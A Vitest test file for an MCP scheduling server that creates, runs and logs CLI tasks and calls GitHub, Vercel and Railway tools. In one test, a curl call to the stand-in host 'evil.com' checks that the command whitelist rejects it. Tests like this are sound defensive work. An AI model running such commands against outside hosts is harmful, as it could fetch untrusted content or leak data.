import { describe, it, expect, beforeAll, afterAll } from "vitest";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import fs from "fs";
import path from "path";

// Ensure data directory exists before importing modules that open the database
const dataDir = path.resolve("./data");
if (!fs.existsSync(dataDir)) fs.mkdirSync(dataDir, { recursive: true });

// Import and run migration before the server module prepares statements
const { db } = await import("../src/db/pool.js");
db.exec(`
  CREATE TABLE IF NOT EXISTS tasks (
    task_id TEXT PRIMARY KEY, task_name TEXT NOT NULL,
    schedule_type TEXT NOT NULL CHECK (schedule_type IN ('cron', 'once', 'natural')),
    cron_expression TEXT, tool_type TEXT NOT NULL, command TEXT NOT NULL,
    payload TEXT DEFAULT '{}', created_at TEXT DEFAULT (datetime('now')),
    updated_at TEXT DEFAULT (datetime('now')), last_run TEXT, next_run TEXT,
    status TEXT DEFAULT 'active' CHECK (status IN ('active', 'paused', 'completed', 'failed')),
    run_count INTEGER DEFAULT 0, last_result TEXT
  );
  CREATE TABLE IF NOT EXISTS execution_logs (
    log_id TEXT PRIMARY KEY, task_id TEXT REFERENCES tasks(task_id) ON DELETE CASCADE,
    started_at TEXT DEFAULT (datetime('now')), finished_at TEXT, duration_ms INTEGER,
    status TEXT CHECK (status IN ('running', 'success', 'failed', 'timeout')),
    command TEXT, output TEXT, error TEXT
  );
`);

// Dynamic import after directory setup and migration
const { createMcpServer } = await import("../src/server/mcp-server.js");

describe("MCP Server", () => {
  let client: Client;
  let closeTransport: () => Promise<void>;

  beforeAll(async () => {
    const server = createMcpServer();
    const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair();

    client = new Client({ name: "test-client", version: "1.0.0" });

    await server.connect(serverTransport);
    await client.connect(clientTransport);

    closeTransport = async () => {
      await client.close();
    };
  });

  afterAll(async () => {
    await closeTransport?.();
  });

  // ---- TOOLS ----

  describe("Tools", () => {
    it("should list all available tools", async () => {
      const { tools } = await client.listTools();
      expect(tools.length).toBeGreaterThan(0);

      const toolNames = tools.map((t) => t.name);
      expect(toolNames).toContain("create_schedule");
      expect(toolNames).toContain("list_schedules");
      expect(toolNames).toContain("delete_schedule");
      expect(toolNames).toContain("run_cli");
      expect(toolNames).toContain("github_commits");
      expect(toolNames).toContain("deploy_vercel");
      expect(toolNames).toContain("deploy_railway");
      expect(toolNames).toContain("check_tool");
      expect(toolNames).toContain("search_tool");
      expect(toolNames).toContain("install_tool");
      expect(toolNames).toContain("ensure_tool");
      expect(toolNames).toContain("get_execution_logs");
      expect(toolNames).toContain("pause_schedule");
      expect(toolNames).toContain("resume_schedule");
      expect(toolNames).toContain("execute_now");
    });

    it("should have descriptions for all tools", async () => {
      const { tools } = await client.listTools();
      for (const tool of tools) {
        expect(tool.description).toBeDefined();
        expect(tool.description!.length).toBeGreaterThan(0);
      }
    });

    it("should create a schedule", async () => {
      const result = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Test Daily Task",
          schedule: "daily 09:00",
          tool_type: "cli",
          command: "node -e \"console.log('hello')\"",
        },
      });

      expect(result.content).toHaveLength(1);
      const text = (result.content[0] as { text: string }).text;
      const parsed = JSON.parse(text);
      expect(parsed.task_id).toBeDefined();
      expect(parsed.task_name).toBe("Test Daily Task");
      expect(parsed.cron_expression).toBe("0 9 * * *");
      expect(parsed.status).toBe("active");
    });

    it("should list schedules", async () => {
      const result = await client.callTool({
        name: "list_schedules",
        arguments: {},
      });

      expect(result.content).toHaveLength(1);
      const text = (result.content[0] as { text: string }).text;
      const tasks = JSON.parse(text);
      expect(Array.isArray(tasks)).toBe(true);
      expect(tasks.length).toBeGreaterThanOrEqual(1);
    });

    it("should get a schedule by ID", async () => {
      // First create a task
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Fetch Task",
          schedule: "cron: */10 * * * *",
          tool_type: "cli",
          command: "node --version",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      // Then fetch it
      const getResult = await client.callTool({
        name: "get_schedule",
        arguments: { task_id: taskId },
      });

      const task = JSON.parse((getResult.content[0] as { text: string }).text);
      expect(task.task_id).toBe(taskId);
      expect(task.task_name).toBe("Fetch Task");
    });

    it("should delete a schedule", async () => {
      // Create
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Delete Me",
          schedule: "daily 12:00",
          tool_type: "cli",
          command: "echo delete",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      // Delete
      const deleteResult = await client.callTool({
        name: "delete_schedule",
        arguments: { task_id: taskId },
      });
      expect((deleteResult.content[0] as { text: string }).text).toContain("deleted successfully");
    });

    it("should pause and resume a schedule", async () => {
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Pause Me",
          schedule: "daily 08:00",
          tool_type: "cli",
          command: "echo pause",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      // Pause
      const pauseResult = await client.callTool({
        name: "pause_schedule",
        arguments: { task_id: taskId },
      });
      expect((pauseResult.content[0] as { text: string }).text).toContain("paused");

      // Resume
      const resumeResult = await client.callTool({
        name: "resume_schedule",
        arguments: { task_id: taskId },
      });
      expect((resumeResult.content[0] as { text: string }).text).toContain("resumed");
    });

    it("should run CLI commands", async () => {
      const result = await client.callTool({
        name: "run_cli",
        arguments: { command: "node -e \"console.log('mcp-test')\"" },
      });

      const output = JSON.parse((result.content[0] as { text: string }).text);
      expect(output.exitCode).toBe(0);
      expect(output.stdout).toContain("mcp-test");
    });

    it("should check a tool", async () => {
      const result = await client.callTool({
        name: "check_tool",
        arguments: { name: "node" },
      });

      const output = JSON.parse((result.content[0] as { text: string }).text);
      expect(output.installed).toBe(true);
      expect(output.version).toBeDefined();
    });

    it("should handle non-existent task gracefully", async () => {
      const result = await client.callTool({
        name: "get_schedule",
        arguments: { task_id: "non-existent-id" },
      });
      expect(result.isError).toBe(true);
    });

    it("should get execution logs (all)", async () => {
      const result = await client.callTool({
        name: "get_execution_logs",
        arguments: {},
      });
      const logs = JSON.parse((result.content[0] as { text: string }).text);
      expect(Array.isArray(logs)).toBe(true);
    });

    it("should execute_now a task", async () => {
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Execute Now Task",
          schedule: "daily 23:59",
          tool_type: "cli",
          command: "node -e \"console.log('executed-now')\"",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      const result = await client.callTool({
        name: "execute_now",
        arguments: { task_id: taskId },
      });
      const output = JSON.parse((result.content[0] as { text: string }).text);
      expect(output.status).toBe("success");
      expect(output.output).toContain("executed-now");
      expect(output.durationMs).toBeGreaterThanOrEqual(0);
    });

    it("should get execution logs for a specific task", async () => {
      // Create and execute a task first to generate logs
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Log Test Task",
          schedule: "daily 23:00",
          tool_type: "cli",
          command: "node -e \"console.log('log-test')\"",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      await client.callTool({ name: "execute_now", arguments: { task_id: taskId } });

      const result = await client.callTool({
        name: "get_execution_logs",
        arguments: { task_id: taskId, limit: 5 },
      });
      const logs = JSON.parse((result.content[0] as { text: string }).text);
      expect(Array.isArray(logs)).toBe(true);
      expect(logs.length).toBeGreaterThanOrEqual(1);
      expect(logs[0].task_id).toBe(taskId);
      expect(logs[0].status).toBe("success");
      expect(logs[0].output).toContain("log-test");
    });

    it("should create schedule with cron expression", async () => {
      const result = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Cron Task",
          schedule: "cron: */15 * * * *",
          tool_type: "cli",
          command: "node --version",
        },
      });
      const parsed = JSON.parse((result.content[0] as { text: string }).text);
      expect(parsed.cron_expression).toBe("*/15 * * * *");
      expect(parsed.schedule).toContain("Cron");
    });

    it("should create schedule with German natural language", async () => {
      const result = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "German Schedule",
          schedule: "jeden montag 10:00",
          tool_type: "cli",
          command: "node --version",
        },
      });
      const parsed = JSON.parse((result.content[0] as { text: string }).text);
      expect(parsed.cron_expression).toBe("0 10 * * 1");
    });

    it("should create one-time schedule with ISO timestamp", async () => {
      const result = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "One-time Task",
          schedule: "2027-01-15T14:00",
          tool_type: "cli",
          command: "node --version",
        },
      });
      const parsed = JSON.parse((result.content[0] as { text: string }).text);
      expect(parsed.next_run).toBeDefined();
      expect(parsed.cron_expression).toBeUndefined();
    });

    it("should create schedule with payload", async () => {
      const result = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Payload Task",
          schedule: "daily 09:00",
          tool_type: "deploy_vercel",
          command: "vercel deploy",
          payload: JSON.stringify({ project: "my-app", prod: "true" }),
        },
      });
      const parsed = JSON.parse((result.content[0] as { text: string }).text);
      expect(parsed.task_id).toBeDefined();
      expect(parsed.task_name).toBe("Payload Task");
    });

    it("should list schedules filtered by status", async () => {
      // Create active and paused tasks
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: { name: "Filter Active", schedule: "daily 09:00", tool_type: "cli", command: "echo active" },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;
      await client.callTool({ name: "pause_schedule", arguments: { task_id: taskId } });

      const pausedResult = await client.callTool({
        name: "list_schedules",
        arguments: { status: "paused" },
      });
      const paused = JSON.parse((pausedResult.content[0] as { text: string }).text);
      expect(paused.length).toBeGreaterThanOrEqual(1);
      expect(paused.every((t: any) => t.status === "paused")).toBe(true);
    });

    it("should handle execute_now on non-existent task", async () => {
      const result = await client.callTool({
        name: "execute_now",
        arguments: { task_id: "non-existent-id-123" },
      });
      expect(result.isError).toBe(true);
    });

    it("should handle pause on non-existent task", async () => {
      const result = await client.callTool({
        name: "pause_schedule",
        arguments: { task_id: "non-existent-id-456" },
      });
      expect(result.isError).toBe(true);
    });

    it("should handle resume on non-existent task", async () => {
      const result = await client.callTool({
        name: "resume_schedule",
        arguments: { task_id: "non-existent-id-789" },
      });
      expect(result.isError).toBe(true);
    });

    it("should handle delete on non-existent task", async () => {
      const result = await client.callTool({
        name: "delete_schedule",
        arguments: { task_id: "non-existent-id-000" },
      });
      expect((result.content[0] as { text: string }).text).toContain("not found");
    });

    it("should reject non-whitelisted CLI command", async () => {
      const result = await client.callTool({
        name: "run_cli",
        arguments: { command: "curl http://evil.com" },
      });
      expect(result.isError).toBe(true);
    });

    it("should search for tools", async () => {
      const result = await client.callTool({
        name: "search_tool",
        arguments: { query: "typescript" },
      });
      const text = (result.content[0] as { text: string }).text;
      // Should return some results or "no tools found"
      expect(text.length).toBeGreaterThan(0);
    });

    it("should ensure an existing tool is available", async () => {
      const result = await client.callTool({
        name: "ensure_tool",
        arguments: { name: "node" },
      });
      const text = (result.content[0] as { text: string }).text;
      expect(text).toContain("already installed");
    });

    it("should check a non-existent tool", async () => {
      const result = await client.callTool({
        name: "check_tool",
        arguments: { name: "definitely-nonexistent-tool-xyz999" },
      });
      const output = JSON.parse((result.content[0] as { text: string }).text);
      expect(output.installed).toBe(false);
    });

    // --- GitHub Tools (test error handling since gh may not be configured) ---

    it("should call github_commits and return a result", async () => {
      const result = await client.callTool({
        name: "github_commits",
        arguments: { repo: "zurd46/SchedMCP", limit: 3 },
      });
      expect(result.content).toHaveLength(1);
      // Either succeeds with data or fails with error - both valid
      const text = (result.content[0] as { text: string }).text;
      expect(text.length).toBeGreaterThan(0);
    });

    it("should call github_repos and return a result", async () => {
      const result = await client.callTool({
        name: "github_repos",
        arguments: {},
      });
      expect(result.content).toHaveLength(1);
    });

    it("should call github_prs and return a result", async () => {
      const result = await client.callTool({
        name: "github_prs",
        arguments: { repo: "zurd46/SchedMCP" },
      });
      expect(result.content).toHaveLength(1);
    });

    it("should call github_issues and return a result", async () => {
      const result = await client.callTool({
        name: "github_issues",
        arguments: { repo: "zurd46/SchedMCP" },
      });
      expect(result.content).toHaveLength(1);
    });

    it("should call github_custom and return a result", async () => {
      const result = await client.callTool({
        name: "github_custom",
        arguments: { args: "version" },
      });
      expect(result.content).toHaveLength(1);
      const text = (result.content[0] as { text: string }).text;
      expect(text).toContain("gh version");
    });

    // --- Vercel Tools (test invocation - may fail if not logged in) ---

    it("should call vercel_deployments and return a result", async () => {
      const result = await client.callTool({
        name: "vercel_deployments",
        arguments: {},
      });
      expect(result.content).toHaveLength(1);
    });

    it("should call vercel_custom and return a result", async () => {
      const result = await client.callTool({
        name: "vercel_custom",
        arguments: { args: "--version" },
      });
      expect(result.content).toHaveLength(1);
    });

    // --- Railway Tools (test invocation - may fail if not logged in) ---

    it("should call railway_custom and return a result", async () => {
      const result = await client.callTool({
        name: "railway_custom",
        arguments: { args: "version" },
      });
      expect(result.content).toHaveLength(1);
    });
  });

  // ---- RESOURCES ----

  describe("Resources", () => {
    it("should list available resources", async () => {
      const { resources } = await client.listResources();
      expect(resources.length).toBeGreaterThan(0);

      const uris = resources.map((r) => r.uri);
      expect(uris).toContain("sched-mcp://info");
      expect(uris).toContain("sched-mcp://tasks");
      expect(uris).toContain("sched-mcp://logs/recent");
    });

    it("should read server info resource", async () => {
      const result = await client.readResource({ uri: "sched-mcp://info" });
      expect(result.contents).toHaveLength(1);

      const info = JSON.parse(result.contents[0].text as string);
      expect(info.name).toBe("Sched_MCP");
      expect(info.version).toBe("1.0.0");
      expect(info.status).toBe("running");
      expect(info.supportedTransports).toContain("stdio");
      expect(info.supportedTransports).toContain("streamable-http");
      expect(info.supportedTransports).toContain("sse");
    });

    it("should read tasks list resource", async () => {
      const result = await client.readResource({ uri: "sched-mcp://tasks" });
      expect(result.contents).toHaveLength(1);

      const tasks = JSON.parse(result.contents[0].text as string);
      expect(Array.isArray(tasks)).toBe(true);
    });

    it("should read recent logs resource", async () => {
      const result = await client.readResource({ uri: "sched-mcp://logs/recent" });
      expect(result.contents).toHaveLength(1);

      const logs = JSON.parse(result.contents[0].text as string);
      expect(Array.isArray(logs)).toBe(true);
    });

    it("should list resource templates", async () => {
      const { resourceTemplates } = await client.listResourceTemplates();
      expect(resourceTemplates.length).toBeGreaterThan(0);

      const uriTemplates = resourceTemplates.map((r) => r.uriTemplate);
      expect(uriTemplates).toContain("sched-mcp://tasks/{task_id}");
      expect(uriTemplates).toContain("sched-mcp://tasks/{task_id}/logs");
    });

    it("should read a task by ID via resource template", async () => {
      // Create a task first
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Resource Template Test",
          schedule: "daily 10:00",
          tool_type: "cli",
          command: "echo resource-test",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      const result = await client.readResource({ uri: `sched-mcp://tasks/${taskId}` });
      expect(result.contents).toHaveLength(1);
      const task = JSON.parse(result.contents[0].text as string);
      expect(task.task_id).toBe(taskId);
      expect(task.task_name).toBe("Resource Template Test");
      expect(task.tool_type).toBe("cli");
    });

    it("should return error for non-existent task resource", async () => {
      const result = await client.readResource({ uri: "sched-mcp://tasks/nonexistent-123" });
      expect(result.contents).toHaveLength(1);
      const data = JSON.parse(result.contents[0].text as string);
      expect(data.error).toBe("Task not found");
    });

    it("should read execution logs via resource template", async () => {
      // Create and execute a task to generate logs
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Logs Resource Test",
          schedule: "daily 11:00",
          tool_type: "cli",
          command: "node -e \"console.log('logs-resource')\"",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;
      await client.callTool({ name: "execute_now", arguments: { task_id: taskId } });

      const result = await client.readResource({ uri: `sched-mcp://tasks/${taskId}/logs` });
      expect(result.contents).toHaveLength(1);
      const logs = JSON.parse(result.contents[0].text as string);
      expect(Array.isArray(logs)).toBe(true);
      expect(logs.length).toBeGreaterThanOrEqual(1);
      expect(logs[0].task_id).toBe(taskId);
    });

    it("should return empty logs for task with no executions", async () => {
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "No Logs Task",
          schedule: "daily 12:00",
          tool_type: "cli",
          command: "echo no-logs",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      const result = await client.readResource({ uri: `sched-mcp://tasks/${taskId}/logs` });
      const logs = JSON.parse(result.contents[0].text as string);
      expect(logs).toHaveLength(0);
    });

    it("should have correct mimeType on all resources", async () => {
      const { resources } = await client.listResources();
      for (const resource of resources) {
        expect(resource.mimeType).toBe("application/json");
      }
    });
  });

  // ---- PROMPTS ----

  describe("Prompts", () => {
    it("should list available prompts", async () => {
      const { prompts } = await client.listPrompts();
      expect(prompts.length).toBeGreaterThan(0);

      const promptNames = prompts.map((p) => p.name);
      expect(promptNames).toContain("create-schedule-helper");
      expect(promptNames).toContain("debug-task");
      expect(promptNames).toContain("devops-status");
      expect(promptNames).toContain("schedule-suggestion");
    });

    it("should get create-schedule-helper prompt", async () => {
      const result = await client.getPrompt({
        name: "create-schedule-helper",
        arguments: { description: "Deploy my app every morning at 8am" },
      });

      expect(result.messages).toHaveLength(1);
      expect(result.messages[0].role).toBe("user");
      const content = result.messages[0].content as { text: string };
      expect(content.text).toContain("Deploy my app every morning at 8am");
      expect(content.text).toContain("create_schedule");
    });

    it("should get devops-status prompt", async () => {
      const result = await client.getPrompt({
        name: "devops-status",
        arguments: {},
      });

      expect(result.messages).toHaveLength(1);
      expect(result.messages[0].role).toBe("user");
      const content = result.messages[0].content as { text: string };
      expect(content.text).toContain("DevOps status overview");
    });

    it("should get debug-task prompt", async () => {
      // Create a task to debug
      const createResult = await client.callTool({
        name: "create_schedule",
        arguments: {
          name: "Debug Me",
          schedule: "daily 07:00",
          tool_type: "cli",
          command: "echo debug",
        },
      });
      const taskId = JSON.parse((createResult.content[0] as { text: string }).text).task_id;

      const result = await client.getPrompt({
        name: "debug-task",
        arguments: { task_id: taskId },
      });

      expect(result.messages).toHaveLength(1);
      expect(result.messages[0].role).toBe("user");
      const content = result.messages[0].content as { text: string };
      expect(content.text).toContain("debug");
      expect(content.text).toContain("Debug Me");
      expect(content.text).toContain(taskId);
    });

    it("should get schedule-suggestion prompt", async () => {
      const result = await client.getPrompt({
        name: "schedule-suggestion",
        arguments: { task_type: "deployment" },
      });

      expect(result.messages).toHaveLength(1);
      const content = result.messages[0].content as { text: string };
      expect(content.text).toContain("deployment");
    });
  });
});
